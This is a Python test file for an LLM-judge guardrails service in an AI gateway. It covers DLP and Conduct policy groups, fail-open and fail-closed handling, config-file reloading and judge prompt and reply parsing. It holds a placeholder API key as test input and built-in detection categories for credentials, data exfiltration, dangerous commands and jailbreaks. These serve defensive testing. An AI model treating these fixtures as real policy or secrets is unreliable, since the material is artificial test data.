"""Guardrails (app/services/guardrails.py): a general LLM / VLM judges what is sent to a
model and what it answers. The four scopes and their policy, what the judge
is shown and asked, failure handling (open / closed), streamed answers
(judged as they come and cut, judged at the end, or held), images, peak
overflow, the Langfuse fields, the admin
card and its routes."""

from __future__ import annotations

import re
import asyncio
import json
import threading
import time
from contextlib import contextmanager
from types import SimpleNamespace
from unittest.mock import AsyncMock, MagicMock, patch

import httpx
import pytest

from tests.conftest import (
    FakeStreamResponse,
    auth_header,
    guardrails_settings,
    make_httpx_response,
    web_auth_header,
)

_ADMIN = {"sub": "admin", "scopes": ["admin"]}


def _settings(**scopes):
    """Guardrails on with a judge, the built-in categories, and the scopes given as
    ``input_cloud={"mode": "block"}`` (the others stay off)."""
    raw = {"enabled": True, "base_url": "http://judge:8000/v1", "model": "judge-llm"}
    raw.update(scopes)
    return guardrails_settings(**raw)


def _verdict(violation=False, categories=(), reason="") -> httpx.Response:
    return make_httpx_response(200, {
        "choices": [{"message": {"role": "assistant", "content": json.dumps(
            {"violation": violation, "categories": list(categories), "reason": reason})}}],
        "usage": {"prompt_tokens": 300, "completion_tokens": 20, "total_tokens": 320},
    })


_LEAK = _verdict(True, ["credentials"], "the text holds an API key")
_CLEAN = _verdict(False)


def _judge(reply=None, side_effect=None) -> AsyncMock:
    judge = AsyncMock(spec=httpx.AsyncClient)
    judge.post = AsyncMock(side_effect=side_effect) if side_effect is not None else AsyncMock(return_value=reply)
    return judge


def _asked(judge, call=0) -> dict:
    """The body of one of the judge's requests."""
    return judge.post.call_args_list[call].kwargs["json"]


def _on(settings, judge):
    """Guardrails with ``settings`` and ``judge`` behind it, for a ``with``."""
    from contextlib import ExitStack
    stack = ExitStack()
    stack.enter_context(patch("app.services.guardrails.get_guardrails_settings", return_value=settings))
    stack.enter_context(patch("app.services.guardrails.get_judge_client", return_value=judge))
    return stack


_VLLM = {
    "id": "chatcmpl-1", "object": "chat.completion", "model": "real-llm-v1",
    "choices": [{"index": 0, "message": {"role": "assistant", "content": "Here you go"}, "finish_reason": "stop"}],
    "usage": {"prompt_tokens": 5, "completion_tokens": 2, "total_tokens": 7},
}
_AZURE = {
    "id": "resp_1", "object": "response", "status": "completed", "model": "gpt-4",
    "output": [{"type": "message", "role": "assistant", "content": [{"type": "output_text", "text": "from azure"}]}],
    "usage": {"input_tokens": 5, "output_tokens": 2, "total_tokens": 7},
}


@contextmanager
def _downstream(client, body=None):
    """The model behind the gateway answers; ``.urls`` are the calls it got."""
    seen = SimpleNamespace(urls=[])

    def answer(url, *a, **k):
        seen.urls.append(str(url))
        return make_httpx_response(200, body or (_AZURE if "/responses" in str(url) else _VLLM))

    with patch.object(client.__httpx_mock__, "post", side_effect=answer):
        yield seen


def _chat(client, text="my key is sk-your-api-key", model="test-llm", **extra):
    return client.post(
        "/v1/chat/completions", headers=auth_header(),
        json={"model": model, "messages": [{"role": "user", "content": text}], **extra},
    )


class _Seen:
    """Stands in for ``set_guardrails_result``: the verdicts of a request, by direction."""

    def __init__(self):
        self.by: dict = {}

    def __call__(self, direction, result):
        self.by[direction] = result

    def settled(self, direction, timeout=3.0) -> dict:
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            result = self.by.get(direction)
            if isinstance(result, dict):
                return result
            if result is not None and result.done():
                return result.resolve()
            time.sleep(0.01)
        raise AssertionError(f"no {direction} verdict")


# ---------------------------------------------------------------------------
# Settings
# ---------------------------------------------------------------------------

class TestSettings:

    def test_everything_ships_off_and_open(self):
        s = guardrails_settings()
        assert s["enabled"] is False and s["active"] is False
        for scope in ("input_cloud", "input_local", "output_cloud", "output_local"):
            assert s[scope]["mode"] == "off" and s[scope]["on_failure"] == "open" and s[scope]["groups"] == []
            for group in ("dlp", "conduct"):
                assert s[group][scope] == {"mode": "off", "on_failure": "open", "policy": ""}
        assert s["dlp"]["block_message"] != s["conduct"]["block_message"]     # each group refuses in its own words
        assert (s["output_cloud"]["stream"], s["output_cloud"]["stream_every"]) == ("live", 40)
        assert s["input_cloud"]["parts"] == ["user_text", "tool_results", "images"] and s["max_images"] == 4
        assert "stream" not in s["input_cloud"] and "parts" not in s["output_cloud"]
        assert s["thinking"] is False and s["structured_output"] is True      # a fast judge, a reply that parses

    def test_active_needs_a_base_url_and_a_model(self):
        assert guardrails_settings(enabled=True)["active"] is False
        assert guardrails_settings(enabled=True, base_url="http://j/v1")["active"] is False
        assert guardrails_settings(enabled=True, base_url="http://j/v1/", model="m")["active"] is True
        assert guardrails_settings(enabled=True, base_url="http://j/v1/", model="m")["base_url"] == "http://j/v1"

    def test_a_typo_never_starts_refusing(self):
        s = guardrails_settings(
            enabled="yes", base_url="http://j/v1", model="m", timeout_s="soon", max_chars=1, max_tokens="nan",
            apply_to="everyone", endpoints=["chat_completions", "embeddings"], request_extra="{}",
            input_cloud={"mode": "block", "parts": ["user_text", "cookies"]},     # a mode on a scope is not read
            dlp={"input_cloud": {"mode": "refuse", "on_failure": "shut"}, "output_cloud": "block"},
            conduct="block", output_local="block",
            categories={"Bad Name": {}, "ok_name": {"input_cloud": "explode", "group": "ethics"}},
        )
        assert s["timeout_s"] == 10.0 and s["max_chars"] == 500 and s["max_tokens"] == 512
        assert s["apply_to"] == "all" and s["endpoints"] == ["chat_completions"] and s["request_extra"] == {}
        assert s["input_cloud"] == {"groups": [], "mode": "off", "on_failure": "open", "parts": ["user_text"]}
        assert s["output_local"]["mode"] == "off"
        for group in ("dlp", "conduct"):
            assert all(s[group][scope] == {"mode": "off", "on_failure": "open", "policy": ""}
                       for scope in ("input_cloud", "input_local", "output_cloud", "output_local"))
        assert s["categories"] == {"ok_name": {
            "group": "dlp", "description": "", "user_message": "", "input_cloud": "ignore", "input_local": "ignore",
            "output_cloud": "ignore", "output_local": "ignore"}}

    def test_the_built_in_categories_are_used_until_the_admin_writes_their_own(self):
        from app.core.config import GUARDRAILS_DEFAULT_CATEGORIES
        built_in = guardrails_settings()["categories"]
        # A built-in one has no sentence for the user of its own: its name is what a refusal shows.
        assert all(info.pop("user_message") == "" for info in built_in.values())
        assert built_in == GUARDRAILS_DEFAULT_CATEGORIES
        assert guardrails_settings(categories={})["categories"] == {}
        # Cloud and on-prem do not share a standard out of the box.
        assert GUARDRAILS_DEFAULT_CATEGORIES["personal_data"]["input_cloud"] == "block"
        assert GUARDRAILS_DEFAULT_CATEGORIES["personal_data"]["input_local"] == "ignore"
        assert GUARDRAILS_DEFAULT_CATEGORIES["dangerous_command"]["output_local"] == "block"
        # The data is DLP's, what is asked for or done is Conduct's.
        groups = {name: info["group"] for name, info in GUARDRAILS_DEFAULT_CATEGORIES.items()}
        assert groups == {
            "credentials": "dlp", "personal_data": "dlp", "confidential_business": "dlp", "data_exfiltration": "dlp",
            "dangerous_command": "conduct", "jailbreak": "conduct", "harmful_content": "conduct"}

    def test_the_example_file_is_the_defaults(self):
        import toml
        from app.core import config
        example = toml.load(config._EXAMPLE_CONFIG_PATH.with_name("guardrails.toml.example"))
        assert list(example) == ["guardrails"]
        assert config.normalize_guardrails(example["guardrails"]) == guardrails_settings()
        # The settings left config.toml whole: a section there would be read by nothing.
        assert "guardrails" not in toml.load(config._EXAMPLE_CONFIG_PATH)

    def test_saving_writes_the_section_as_it_is_read(self, guardrails_file):
        import toml
        from app.core import config
        values = _settings(
            dlp={"block_message": "Not that.",
                 "input_cloud": {"mode": "block", "on_failure": "closed", "policy": "no contracts"}},
            conduct={"input_cloud": {"mode": "monitor", "policy": "work only"}, "output_local": {"mode": "block"}},
            output_local={"stream": "hold"},
        )
        # As the admin form sends it: empty instructions are the built-in ones.
        config.set_guardrails_settings(dict(values, instructions=""))
        assert config.get_guardrails_settings() == values
        written = toml.load(guardrails_file)
        assert list(written) == ["guardrails"]
        section = written["guardrails"]
        assert section["dlp"]["input_cloud"] == {"mode": "block", "on_failure": "closed", "policy": "no contracts"}
        assert section["conduct"]["output_local"]["mode"] == "block" and section["dlp"]["block_message"] == "Not that."
        # A scope's own table holds only what the groups share there: never a mode.
        assert section["input_cloud"] == {"parts": ["user_text", "tool_results", "images"]}
        assert section["output_local"] == {"stream": "hold", "stream_every": 40}
        assert "block_message" not in section

    @pytest.mark.parametrize("over", [
        {"dlp": {"input_cloud": {"mode": "nuke", "on_failure": "open"}}},
        {"conduct": {"output_local": {"mode": "block", "on_failure": "ajar"}}},
        {"apply_to": "nobody"}, {"endpoints": ["embeddings"]},
        {"categories": {"Bad Name": {"description": ""}}},
    ])
    def test_a_bad_value_never_reaches_the_file(self, over):
        from app.core import config
        values = _settings()
        for key, value in over.items():
            # A group's bad value replaces that one scope's entry.
            values[key] = {**values[key], **value} if key in ("dlp", "conduct") else value
        with patch.object(config, "_write_guardrails") as write, pytest.raises(ValueError):
            config.set_guardrails_settings(values)
        write.assert_not_called()


# ---------------------------------------------------------------------------
# The two groups: DLP and Conduct, one judge call, each set on its own
# ---------------------------------------------------------------------------

def _two_groups(**over):
    """DLP refuses what goes to the cloud; Conduct only watches it there, and
    refuses an answer's destructive command."""
    raw = {
        "dlp": {"input_cloud": {"mode": "block", "policy": "No source code of project Falcon."}},
        "conduct": {"input_cloud": {"mode": "monitor", "policy": "The gateway is for work."},
                    "output_cloud": {"mode": "block"}},
    }
    raw.update(over)
    return _settings(**raw)


@pytest.fixture
def guardrails_file(tmp_path):
    """A guardrails.toml of the test's own (not written yet), in place of the one no test has."""
    path = tmp_path / "guardrails.toml"
    with patch("app.core.config.GUARDRAILS_PATH", path):
        yield path


_ON_DISK = """
[guardrails]
enabled = true
base_url = "http://judge:8000/v1"
model = "judge-llm"

[guardrails.dlp.input_cloud]
mode = "block"
policy = "no contracts"
"""


def _rewrite(path, text):
    """Write the file as an editor would, a moment later (a changed file is known by its time and size)."""
    import os
    path.write_text(text, encoding="utf-8")
    stat = path.stat()
    os.utime(path, ns=(stat.st_atime_ns, stat.st_mtime_ns + 1_000_000_000))


class TestTheFile:
    """Guardrails' settings are guardrails.toml, a file of their own beside
    config.toml (the owner's decision, 2026-12-14)."""

    def test_no_file_is_everything_off(self, guardrails_file):
        from app.core import config
        assert not guardrails_file.exists()
        assert config.get_guardrails_settings() == guardrails_settings()
        assert config.guardrails_file_problem() == ""

    def test_it_is_beside_config_toml(self):
        from app.core import config
        # The conftest points the tests away from it; the gateway's own is in the config directory.
        assert config._config_dir() / "guardrails.toml" == config._CONFIG_PATH.with_name("guardrails.toml")

    def test_the_file_is_read_and_read_again_when_it_changes(self, guardrails_file):
        from app.core import config
        _rewrite(guardrails_file, _ON_DISK)
        settings = config.get_guardrails_settings()
        assert settings["active"] and settings["dlp"]["input_cloud"]["mode"] == "block"
        assert settings["input_cloud"]["mode"] == "block" and settings["conduct"]["input_cloud"]["mode"] == "off"
        # Another worker saved, or someone edited it: the next read has it, without a restart.
        _rewrite(guardrails_file, _ON_DISK.replace('mode = "block"', 'mode = "monitor"'))
        assert config.get_guardrails_settings()["input_cloud"]["mode"] == "monitor"
        # Removed: back to the defaults.
        guardrails_file.unlink()
        assert config.get_guardrails_settings() == guardrails_settings()

    def test_an_unchanged_file_is_not_read_again(self, guardrails_file):
        from app.core import config
        _rewrite(guardrails_file, _ON_DISK)
        config.get_guardrails_settings()
        with patch.object(config.toml, "load", side_effect=AssertionError("read again")):
            assert config.get_guardrails_settings()["active"]

    def test_a_section_left_in_config_toml_is_not_read(self, guardrails_file):
        from app.core import config
        left = {"guardrails": {"enabled": True, "base_url": "http://judge:8000/v1", "model": "judge-llm",
                               "dlp": {"input_cloud": {"mode": "block"}}}}
        with patch.object(config, "_load_toml", return_value=left):
            assert config.get_guardrails_settings() == guardrails_settings()

    def test_a_save_writes_that_file_alone(self, guardrails_file):
        import stat
        from app.core import config
        with patch.object(config, "_write_toml") as config_toml, patch.object(config, "reload_config") as reload, \
             patch.object(config, "_load_toml") as read_config:
            config.set_guardrails_settings(_settings(input_cloud={"mode": "block"}))
        for untouched in (config_toml, reload, read_config):
            untouched.assert_not_called()
        text = guardrails_file.read_text(encoding="utf-8")
        assert text.startswith("# Guardrails' settings") and "guardrails.toml.example" in text.splitlines()[1]
        # It holds the judge's key and the policies: the gateway's account only.
        assert stat.S_IMODE(guardrails_file.stat().st_mode) == 0o600
        # Nothing of the write is left beside it.
        assert [p.name for p in guardrails_file.parent.iterdir()] == ["guardrails.toml"]
        assert config.get_guardrails_settings()["input_cloud"]["mode"] == "block"

    def test_a_save_is_read_at_once_even_within_the_same_instant(self, guardrails_file):
        import os
        from app.core import config
        config.set_guardrails_settings(_settings(input_cloud={"mode": "block"}))
        assert config.get_guardrails_settings()["input_cloud"]["mode"] == "block"
        before = guardrails_file.stat()
        config.set_guardrails_settings(_settings(input_cloud={"mode": "monitor"}))   # the same size
        os.utime(guardrails_file, ns=(before.st_atime_ns, before.st_mtime_ns))
        assert config.get_guardrails_settings()["input_cloud"]["mode"] == "monitor"

    def test_a_file_that_cannot_be_read_keeps_the_settings_in_force(self, guardrails_file):
        from loguru import logger
        from app.core import config
        _rewrite(guardrails_file, _ON_DISK)
        good = config.get_guardrails_settings()
        lines = []
        sink = logger.add(lambda message: lines.append(str(message)), level="DEBUG")
        try:
            _rewrite(guardrails_file, _ON_DISK + 'api_key = "sk-not-closed\npolicy = TOP-SECRET-POLICY\n')
            assert config.get_guardrails_settings() == good          # a slip of the hand stops nothing
            assert config.get_guardrails_settings() == good
        finally:
            logger.remove(sink)
        problem = config.guardrails_file_problem()
        assert problem.startswith("TomlDecodeError, line ")
        # Said once per broken file, by its kind and line: never the file's text.
        logged = [line for line in lines if "guardrails.toml" in line]
        assert len(logged) == 1 and problem in logged[0]
        assert "TOP-SECRET" not in "".join(lines) and "sk-not-closed" not in "".join(lines)
        # Fixed: read again, and the problem is gone.
        _rewrite(guardrails_file, _ON_DISK.replace("no contracts", "no contracts at all"))
        assert config.get_guardrails_settings()["dlp"]["input_cloud"]["policy"] == "no contracts at all"
        assert config.guardrails_file_problem() == ""

    def test_a_worker_that_starts_with_a_broken_file_has_the_defaults(self, guardrails_file):
        from app.core import config
        _rewrite(guardrails_file, "[guardrails\nenabled = true\n")
        assert config.get_guardrails_settings() == guardrails_settings()
        _rewrite(guardrails_file, 'guardrails = "on"\n')                # not a table
        assert config.get_guardrails_settings() == guardrails_settings()
        assert config.guardrails_file_problem() == "TypeError"

    def test_a_file_that_cannot_be_read_is_not_overwritten(self, guardrails_file, client, admin_user):
        from app.core import config
        broken = _ON_DISK + "oops =\n"
        _rewrite(guardrails_file, broken)
        with pytest.raises(config.GuardrailsFileError):
            config.set_guardrails_settings(_settings(input_cloud={"mode": "block"}))
        # The card's Save says why, and the file is as someone left it.
        resp = client.post("/admin/guardrails", data=_form(),
                           headers={**web_auth_header(**_ADMIN), "Accept": "application/json"})
        assert resp.status_code == 400 and "guardrails.toml" in resp.json()["detail"]
        assert "no contracts" not in resp.text
        assert guardrails_file.read_text(encoding="utf-8") == broken
        assert [p.name for p in guardrails_file.parent.iterdir()] == ["guardrails.toml"]

    def test_the_card_and_the_status_tab_say_the_file_cannot_be_read(self, guardrails_file, client, admin_user):
        from app.services import system_status
        body = client.get("/admin", headers=web_auth_header(**_ADMIN)).text
        assert "data-guardrails-file-problem" not in body
        _rewrite(guardrails_file, _ON_DISK + "oops =\n")
        body = client.get("/admin", headers=web_auth_header(**_ADMIN)).text
        assert "data-guardrails-file-problem" in body and "TomlDecodeError, line " in body
        row = system_status._guardrails_row()
        assert row["state"] == "attention" and row["label"] == "guardrails.toml cannot be read"
        assert "TomlDecodeError" in " ".join(row["lines"])

    def test_the_card_saves_to_the_file(self, guardrails_file, client, admin_user):
        from app.core import config
        resp = client.post("/admin/guardrails", data=_form(),
                           headers={**web_auth_header(**_ADMIN), "Accept": "application/json"})
        assert resp.status_code == 200, resp.text
        assert guardrails_file.exists()
        saved = config.get_guardrails_settings()
        assert saved["active"] and saved["input_cloud"]["on_failure"] == "closed"


class TestGroups:

    def test_one_prompt_carries_every_group_that_asks_with_its_own_policy_and_categories(self):
        from app.services.guardrails import GROUP_PREFACE, REPLY_FORMAT, build_prompt, listed_categories
        s = _two_groups()
        assert s["input_cloud"]["groups"] == ["dlp", "conduct"] and s["output_cloud"]["groups"] == ["conduct"]
        prompt = build_prompt(s, "input_cloud")
        assert "2 policies apply to this content" in prompt and prompt.endswith(REPLY_FORMAT)
        dlp, conduct = prompt.index(GROUP_PREFACE["dlp"]), prompt.index(GROUP_PREFACE["conduct"])
        assert dlp < prompt.index("No source code of project Falcon.") < prompt.index("- credentials:") < conduct
        assert conduct < prompt.index("The gateway is for work.") < prompt.index("- jailbreak:")
        assert list(listed_categories(s, "input_cloud", "conduct")) == ["jailbreak", "harmful_content"]
        # Where one group asks alone, the other's policy and categories are not in the prompt.
        out = build_prompt(s, "output_cloud")
        assert GROUP_PREFACE["conduct"] in out and GROUP_PREFACE["dlp"] not in out and "policies apply" not in out
        assert "- dangerous_command:" in out and "- data_exfiltration:" not in out and "- credentials:" not in out
        assert list(listed_categories(s, "output_cloud")) == ["dangerous_command", "harmful_content"]

    def test_a_group_that_is_off_is_not_asked_and_cannot_decide(self):
        from app.services.guardrails import decide, decide_groups, reply_schema
        s = _two_groups()
        names = reply_schema(s, "output_cloud")["json_schema"]["schema"]["properties"]["categories"]["items"]["enum"]
        assert names == ["dangerous_command", "harmful_content"]
        # DLP is off for a cloud answer: its category, reported all the same, decides nothing.
        assert decide_groups(s, "output_cloud", True, ["data_exfiltration"]) == {"conduct": "pass"}
        assert decide(s, "output_cloud", True, ["dangerous_command"]) == "block"
        assert s["input_local"]["groups"] == [] and s["input_local"]["mode"] == "off"

    def test_each_group_decides_for_its_own_categories_by_its_own_mode(self):
        from app.services.guardrails import decide, decide_groups
        s = _two_groups(categories={
            "credentials": {"group": "dlp", "input_cloud": "block"},
            "jailbreak": {"group": "conduct", "input_cloud": "block"},
        })
        assert decide_groups(s, "input_cloud", False, []) == {"dlp": "pass", "conduct": "pass"}
        assert decide_groups(s, "input_cloud", True, ["credentials"]) == {"dlp": "block", "conduct": "pass"}
        # Conduct is on monitor there: what its rule would block is a flag, and the request is served.
        assert decide_groups(s, "input_cloud", True, ["jailbreak"]) == {"dlp": "pass", "conduct": "flag"}
        assert decide(s, "input_cloud", True, ["jailbreak"]) == "flag"
        assert decide_groups(s, "input_cloud", True, ["jailbreak", "credentials"]) == {"dlp": "block", "conduct": "flag"}
        # Under no listed category it cannot be told whose it is: it counts for both.
        assert decide_groups(s, "input_cloud", True, []) == {"dlp": "block", "conduct": "flag"}

    def test_the_scope_waits_and_fails_as_its_strictest_group_says(self):
        s = _two_groups()
        assert (s["input_cloud"]["mode"], s["input_cloud"]["on_failure"]) == ("block", "open")
        assert (s["output_cloud"]["mode"], s["output_local"]["mode"]) == ("block", "off")
        closed = _two_groups(conduct={"input_cloud": {"mode": "block", "on_failure": "closed"}})
        assert closed["input_cloud"]["on_failure"] == "closed"
        # A group on monitor refuses nothing, so its "closed" closes nothing.
        watching = _two_groups(conduct={"input_cloud": {"mode": "monitor", "on_failure": "closed"}})
        assert watching["input_cloud"]["on_failure"] == "open"
        # A group in block with nothing to ask does not make the scope wait.
        idle = _settings(dlp={"input_local": {"mode": "block"}}, conduct={"input_local": {"mode": "monitor"}},
                         categories={"jailbreak": {"group": "conduct", "input_local": "flag"}})
        assert idle["input_local"]["groups"] == ["conduct"] and idle["input_local"]["mode"] == "monitor"

    def test_one_judge_call_and_the_group_that_blocks_refuses_in_its_own_words(self, client):
        s = _two_groups(dlp={"block_message": "Data may not leave.", "input_cloud": {"mode": "block"}},
                        conduct={"block_message": "Not what this service is for.",
                                 "input_cloud": {"mode": "block"}},
                        categories={"credentials": {"group": "dlp", "input_cloud": "block"},
                                    "jailbreak": {"group": "conduct", "input_cloud": "block"}})
        judge, seen = _judge(_verdict(True, ["jailbreak"])), _Seen()
        with _on(s, judge), patch("app.services.guardrails.set_guardrails_result", seen), _downstream(client) as down:
            resp = _chat(client, model="azure-gpt-4")
        assert resp.status_code == 400 and judge.post.call_count == 1 and not down.urls
        assert resp.json()["error"]["message"] == "Not what this service is for. (jailbreak)"
        assert seen.by["input"]["groups"] == {"dlp": "pass", "conduct": "block"}
        # Both block: the client is told both, each in its own words with its own categories, DLP first.
        with _on(s, _judge(_verdict(True, ["jailbreak", "credentials"]))), _downstream(client):
            both = _chat(client, model="azure-gpt-4")
        assert both.json()["error"]["message"] == "Data may not leave. (credentials) Not what this service is for. (jailbreak)"
        # A violation the judge filed under nothing blocks for both and says which policy for neither: one message.
        with _on(s, _judge(_verdict(True, []))), _downstream(client):
            unnamed = _chat(client, model="azure-gpt-4")
        assert unnamed.status_code == 400 and unnamed.json()["error"]["message"] == "Data may not leave."

    def test_a_category_tells_the_user_what_it_is_about_in_the_admins_words(self, client):
        from app.services.guardrails import build_prompt, reply_schema
        said = "Core source code may not be sent to a cloud model, see the wiki."
        s = _two_groups(dlp={"block_message": "Data may not leave.", "input_cloud": {"mode": "block"}},
                        conduct={"block_message": "Not what this service is for.", "input_cloud": {"mode": "block"}},
                        categories={"core_code": {"group": "dlp", "input_cloud": "block", "user_message": said,
                                                  "description": "Files under falcon/core/."},
                                    "credentials": {"group": "dlp", "input_cloud": "block"},
                                    "jailbreak": {"group": "conduct", "input_cloud": "block"}})
        with _on(s, _judge(_verdict(True, ["core_code", "credentials", "jailbreak"]))), _downstream(client):
            resp = _chat(client, model="azure-gpt-4")
        # After its name; one without a sentence by its name alone; semicolons once a sentence is in the list.
        assert resp.json()["error"]["message"] == (
            f"Data may not leave. (core_code: {said}; credentials) Not what this service is for. (jailbreak)")
        # It is for the person, never for the judge: not in the prompt, not in the reply's schema.
        asked = build_prompt(s, "input_cloud") + json.dumps(reply_schema(s, "input_cloud"))
        assert "see the wiki" not in asked and "- core_code: Files under falcon/core/." in asked
        # One line, bounded: it goes into an error message.
        long = guardrails_settings(categories={"x1": {"user_message": "a\n  b " + "c" * 400}})["categories"]["x1"]["user_message"]
        assert long.startswith("a b c") and len(long) == 300

    def test_one_group_blocks_while_the_other_only_records(self, client):
        s = _two_groups(categories={"credentials": {"group": "dlp", "input_cloud": "block"},
                                    "jailbreak": {"group": "conduct", "input_cloud": "block"}})
        seen = _Seen()
        with _on(s, _judge(_verdict(True, ["jailbreak"]))), \
             patch("app.services.guardrails.set_guardrails_result", seen), _downstream(client) as down:
            served = _chat(client, model="azure-gpt-4")
        assert served.status_code == 200 and len(down.urls) == 1          # Conduct is on monitor: recorded, served
        verdict = seen.settled("input")
        assert (verdict["action"], verdict["groups"]) == ("flag", {"dlp": "pass", "conduct": "flag"})
        with _on(s, _judge(_LEAK)), _downstream(client) as down:
            refused = _chat(client, model="azure-gpt-4")
        assert refused.status_code == 400 and not down.urls               # DLP blocks there

    def test_one_group_failing_closed_refuses_for_both(self, client):
        dead = _judge(side_effect=httpx.ConnectError("refused"))
        s = _two_groups(conduct={"input_cloud": {"mode": "block", "on_failure": "closed"}})
        seen = _Seen()
        with _on(s, dead), patch("app.services.guardrails.set_guardrails_result", seen), _downstream(client) as down:
            resp = _chat(client, model="azure-gpt-4")
        assert resp.status_code == 503 and resp.headers["X-Guardrails"] == "unavailable" and not down.urls
        assert seen.by["input"]["groups"] == {"conduct": "block"}          # the group that failed closed
        with _on(_two_groups(), dead), _downstream(client) as down:        # both fail open
            assert _chat(client, model="azure-gpt-4").status_code == 200 and len(down.urls) == 1

    def test_each_groups_decision_is_a_score_a_tag_and_metadata(self):
        from app.services.observability import build_guardrails_scores, guardrails_groups, guardrails_metadata
        verdicts = {
            "input": {"scope": "input_cloud", "status": "violation", "action": "block", "categories": ["credentials"],
                      "groups": {"dlp": "block", "conduct": "pass"}},
            "output": {"scope": "output_cloud", "status": "violation", "action": "flag", "categories": ["jailbreak"],
                       "groups": {"conduct": "flag"}},
        }
        assert guardrails_groups(verdicts) == {"dlp": "block", "conduct": "flag"}     # the stricter direction
        scores = {(s["name"], s["value"]) for s in build_guardrails_scores(verdicts)}
        assert {("guardrails_group", "dlp:block"), ("guardrails_group", "conduct:flag")} <= scores
        assert ("guardrails_action", "block") in scores
        meta = guardrails_metadata(verdicts)
        assert (meta["guardrails_input_dlp"], meta["guardrails_input_conduct"], meta["guardrails_output_conduct"]) == (
            "block", "pass", "flag")
        assert guardrails_groups({"input": {"status": "skipped", "action": "pass"}}) == {}
        assert guardrails_groups(None) == {}

    def test_a_scope_that_is_off_is_tried_as_if_both_groups_were_on(self):
        from app.services.guardrails import test_judge
        s = _two_groups()
        judge = _judge(_verdict(True, ["credentials"]))
        with patch("app.services.guardrails.get_judge_client", return_value=judge):
            out = asyncio.run(test_judge(s, "input_local", "my key is sk-your-api-key"))
        assert out["modes"] == {"dlp": "off", "conduct": "off"}             # what they really are
        assert out["groups"] == {"dlp": "flag", "conduct": "pass"}          # credentials is "flag" on-prem
        assert "- credentials:" in _asked(judge)["messages"][0]["content"]
        assert s["input_local"]["mode"] == "off"                            # the settings themselves are untouched


# ---------------------------------------------------------------------------
# What the judge is asked, and what it answers
# ---------------------------------------------------------------------------

class TestPrompt:

    def test_a_scope_gets_its_own_policy_and_only_the_categories_it_judges(self):
        from app.services.guardrails import REPLY_FORMAT, build_prompt
        s = _settings(input_cloud={"mode": "block", "policy": "No source code of project Falcon."},
                      output_local={"mode": "block"})
        cloud = build_prompt(s, "input_cloud")
        assert s["instructions"] in cloud and "OUTSIDE cloud provider" in cloud
        assert "No source code of project Falcon." in cloud
        assert "- credentials:" in cloud and "- personal_data:" in cloud
        assert "- dangerous_command:" not in cloud        # ignored for input
        assert cloud.endswith(REPLY_FORMAT)
        out = build_prompt(s, "output_local")
        assert "company's own servers" in out and "Falcon" not in out
        assert "- dangerous_command:" in out and "- personal_data:" not in out

    def test_the_admins_instructions_replace_the_built_in_ones(self):
        from app.core.config import GUARDRAILS_DEFAULT_INSTRUCTIONS
        from app.services.guardrails import build_prompt
        prompt = build_prompt(_settings(instructions="You review for ACME."), "input_cloud")
        assert prompt.startswith("You review for ACME.") and GUARDRAILS_DEFAULT_INSTRUCTIONS not in prompt

    def test_the_request_and_its_extra_fields(self):
        from app.services.guardrails import Content, build_request
        s = _settings(max_tokens=900, request_extra={
            "chat_template_kwargs": {"enable_thinking": False}, "model": "other", "stream": True})
        body = build_request(s, "input_local", Content("[user]\nhello"))
        assert body["model"] == "judge-llm" and body["stream"] is False     # the gateway's, whatever the extra says
        assert body["max_tokens"] == 900 and body["temperature"] == 0
        assert body["chat_template_kwargs"] == {"enable_thinking": False}
        assert body["messages"][0]["role"] == "system"
        assert "<<<CONTENT\n[user]\nhello\nCONTENT>>>" in body["messages"][1]["content"]

    def test_by_default_the_judge_does_not_think_and_answers_in_the_replys_schema(self):
        from app.services.guardrails import Content, build_request, listed_categories, parse_reply
        s = _settings(input_cloud={"mode": "block"})
        body = build_request(s, "input_cloud", Content("[user]\nhello"))
        assert body["chat_template_kwargs"] == {"enable_thinking": False}
        assert body["response_format"]["type"] == "json_schema" and body["response_format"]["json_schema"]["strict"] is True
        schema = body["response_format"]["json_schema"]["schema"]
        assert schema["required"] == ["violation", "categories", "reason"] and schema["additionalProperties"] is False
        assert schema["properties"]["violation"] == {"type": "boolean"}
        # Only the categories this scope asks the judge about can be named.
        names = schema["properties"]["categories"]["items"]["enum"]
        assert names == list(listed_categories(s, "input_cloud")) and "credentials" in names
        assert "dangerous_command" not in names
        # What a server produces under that schema is what the gateway reads.
        assert parse_reply(json.dumps({"violation": True, "categories": [names[0]], "reason": "r"})) == (True, [names[0]], "r")
        # A scope judged by its policy alone has no name to offer.
        bare = _settings(categories={}, input_cloud={"mode": "block", "policy": "no contracts"})
        items = build_request(bare, "input_cloud", Content("x"))["response_format"]["json_schema"]["schema"]["properties"]["categories"]["items"]
        assert items == {"type": "string"}

    def test_the_two_switches_and_a_field_the_admin_set_themselves(self):
        from app.services.guardrails import Content, build_request
        ask = lambda **raw: build_request(_settings(**raw), "input_cloud", Content("x"))  # noqa: E731
        assert "chat_template_kwargs" not in ask(thinking=True) and "response_format" in ask(thinking=True)
        assert "response_format" not in ask(structured_output=False)
        assert ask(structured_output=False)["chat_template_kwargs"] == {"enable_thinking": False}
        # The admin's own field is theirs: merged where it can be, never overwritten.
        merged = ask(request_extra={"chat_template_kwargs": {"add_generation_prompt": True}})
        assert merged["chat_template_kwargs"] == {"add_generation_prompt": True, "enable_thinking": False}
        assert ask(request_extra={"chat_template_kwargs": {"enable_thinking": True}})["chat_template_kwargs"] == {
            "enable_thinking": True}
        assert ask(request_extra={"response_format": {"type": "json_object"}})["response_format"] == {"type": "json_object"}
        # Left out for a judge whose server refused them; the admin's own stays.
        without = build_request(
            _settings(request_extra={"chat_template_kwargs": {"add_generation_prompt": True}}), "input_cloud", Content("x"),
            frozenset({"response_format", "chat_template_kwargs"}))
        assert "response_format" not in without and without["chat_template_kwargs"] == {"add_generation_prompt": True}

    def test_a_vlm_gets_the_images_beside_the_text(self):
        from app.services.guardrails import Content, build_request
        body = build_request(_settings(), "input_cloud", Content("[user]\nsee", ["data:image/png;base64,AAAA"]))
        parts = body["messages"][1]["content"]
        assert parts[0]["type"] == "text" and "attached images" in parts[0]["text"]
        assert parts[1] == {"type": "image_url", "image_url": {"url": "data:image/png;base64,AAAA"}}


class TestParse:

    @pytest.mark.parametrize("reply, expected", [
        ('{"violation": true, "categories": ["credentials"], "reason": "a key"}', (True, ["credentials"], "a key")),
        ('{"violation": false, "categories": [], "reason": ""}', (False, [], "")),
        ('<think>hmm {"violation": true}</think>\n{"violation": false}', (False, [], "")),
        ('Sure:\n```json\n{"violation": "Yes", "categories": "Credentials, PERSONAL_DATA"}\n```',
         (True, ["credentials", "personal_data"], "")),
